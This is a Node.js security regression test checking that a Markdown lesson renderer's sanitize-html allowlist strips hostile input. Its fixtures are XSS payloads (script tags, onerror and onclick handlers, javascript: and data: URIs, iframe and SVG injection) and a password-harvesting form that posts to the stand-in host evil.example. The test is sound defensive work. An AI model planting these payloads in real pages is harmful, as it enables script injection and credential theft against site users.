#!/usr/bin/env node
/**
 * Security regression test for the Academy lesson Markdown rendering
 * pipeline (marked -> sanitize-html -> dangerouslySetInnerHTML in
 * LessonDetailClient.tsx). Run via `npm run test:security`.
 *
 * This does NOT touch src/content/academy/lessons/ — these fixtures are
 * malicious by design and must never exist as real lesson files (draft
 * status is a routing boundary, not a security boundary, so a malicious
 * "draft" lesson sitting in the real content directory would still be a
 * bad idea even though it can't be reached publicly). Everything here is
 * an in-memory string, fed directly into the same sanitize-html options
 * src/lib/academy.ts uses, and discarded when the process exits.
 *
 * Keep the allowlist in src/lib/academy.ts's LESSON_HTML_SANITIZE_OPTIONS
 * in sync with the options object below — this script intentionally
 * duplicates it (rather than importing the TS module) so it can run with
 * plain Node and no build step, but that means a change to one without
 * the other will make this test stop actually testing what ships.
 */
import sanitizeHtml from "sanitize-html";
import { marked } from "marked";

// Mirrors src/lib/academy.ts's LESSON_HTML_SANITIZE_OPTIONS exactly.
const SANITIZE_OPTIONS = {
  allowedTags: [
    "p", "br", "hr",
    "h1", "h2", "h3", "h4",
    "ul", "ol", "li",
    "strong", "b", "em", "i", "code", "pre",
    "a", "blockquote",
    "table", "thead", "tbody", "tr", "th", "td",
    "img",
  ],
  allowedAttributes: {
    a: ["href", "title"],
    img: ["src", "alt", "title"],
  },
  allowedSchemes: ["http", "https", "mailto"],
  allowedSchemesByTag: {
    img: ["http", "https"],
  },
  allowProtocolRelative: false,
  disallowedTagsMode: "discard",
};

function renderLesson(markdown) {
  const html = marked.parse(markdown, { async: false });
  return sanitizeHtml(html, SANITIZE_OPTIONS);
}

// Each case: a hostile Markdown/HTML snippet, and assertions about what
// must NOT survive sanitization. `mustNotContain` substrings are checked
// case-insensitively against the final sanitized HTML.
const CASES = [
  {
    name: "raw <script> tag",
    markdown: "Some text.\n\n<script>alert('xss')</script>\n\nMore text.",
    mustNotContain: ["<script", "alert("],
  },
  {
    name: "inline event handler on an allowed tag",
    markdown: '<p onclick="alert(1)">click me</p>',
    mustNotContain: ["onclick"],
  },
  {
    name: "img onerror handler",
    markdown: '<img src="x" onerror="alert(1)">',
    mustNotContain: ["onerror"],
  },
  {
    name: "javascript: URI in a link",
    markdown: "[click here](javascript:alert('xss'))",
    mustNotContain: ["javascript:"],
  },
  {
    name: "data: URI image (disallowed — hosted images only)",
    markdown: "![x](data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9ImFsZXJ0KDEpIi8+)",
    mustNotContain: ["data:"],
  },
  {
    name: "iframe injection",
    markdown: '<iframe src="https://evil.example/"></iframe>',
    mustNotContain: ["<iframe"],
  },
  {
    name: "form/input injection (credential-harvesting pattern)",
    markdown: '<form action="https://evil.example/collect"><input name="password"></form>',
    mustNotContain: ["<form", "<input"],
  },
  {
    name: "style attribute (CSS-based exfiltration / clickjacking vector)",
    markdown: '<p style="position:fixed;top:0;left:0;width:100%;height:100%">overlay</p>',
    mustNotContain: ['style="'],
  },
  {
    name: "SVG with embedded script (mXSS-style vector)",
    markdown: '<svg><script>alert(1)</script></svg>',
    mustNotContain: ["<svg", "<script"],
  },
  {
    name: "legitimate formatting survives (negative control)",
    markdown:
      "# Heading\n\nA paragraph with **bold**, *italic*, and a [safe link](https://example.com).\n\n- one\n- two\n\n| A | B |\n|---|---|\n| 1 | 2 |",
    mustContain: ["<h1", "<strong>bold</strong>", "<em>italic</em>", 'href="https://example.com"', "<table"],
  },
];

let failures = 0;

for (const testCase of CASES) {
  const rendered = renderLesson(testCase.markdown);
  const lower = rendered.toLowerCase();

  for (const bad of testCase.mustNotContain ?? []) {
    if (lower.includes(bad.toLowerCase())) {
      failures++;
      console.error(`FAIL  [${testCase.name}]: output still contains "${bad}"`);
      console.error(`      rendered: ${rendered}`);
    }
  }
  for (const good of testCase.mustContain ?? []) {
    if (!rendered.includes(good)) {
      failures++;
      console.error(`FAIL  [${testCase.name}]: expected output to contain "${good}" but it didn't`);
      console.error(`      rendered: ${rendered}`);
    }
  }
  if (!(testCase.mustNotContain?.some((b) => lower.includes(b.toLowerCase())) ||
        testCase.mustContain?.some((g) => !rendered.includes(g)))) {
    console.log(`PASS  [${testCase.name}]`);
  }
}

if (failures > 0) {
  console.error(`\nMarkdown security test FAILED — ${failures} assertion(s) did not hold.`);
  process.exit(1);
}

console.log(`\nMarkdown security test passed — ${CASES.length} case(s) checked, 0 issues.`);
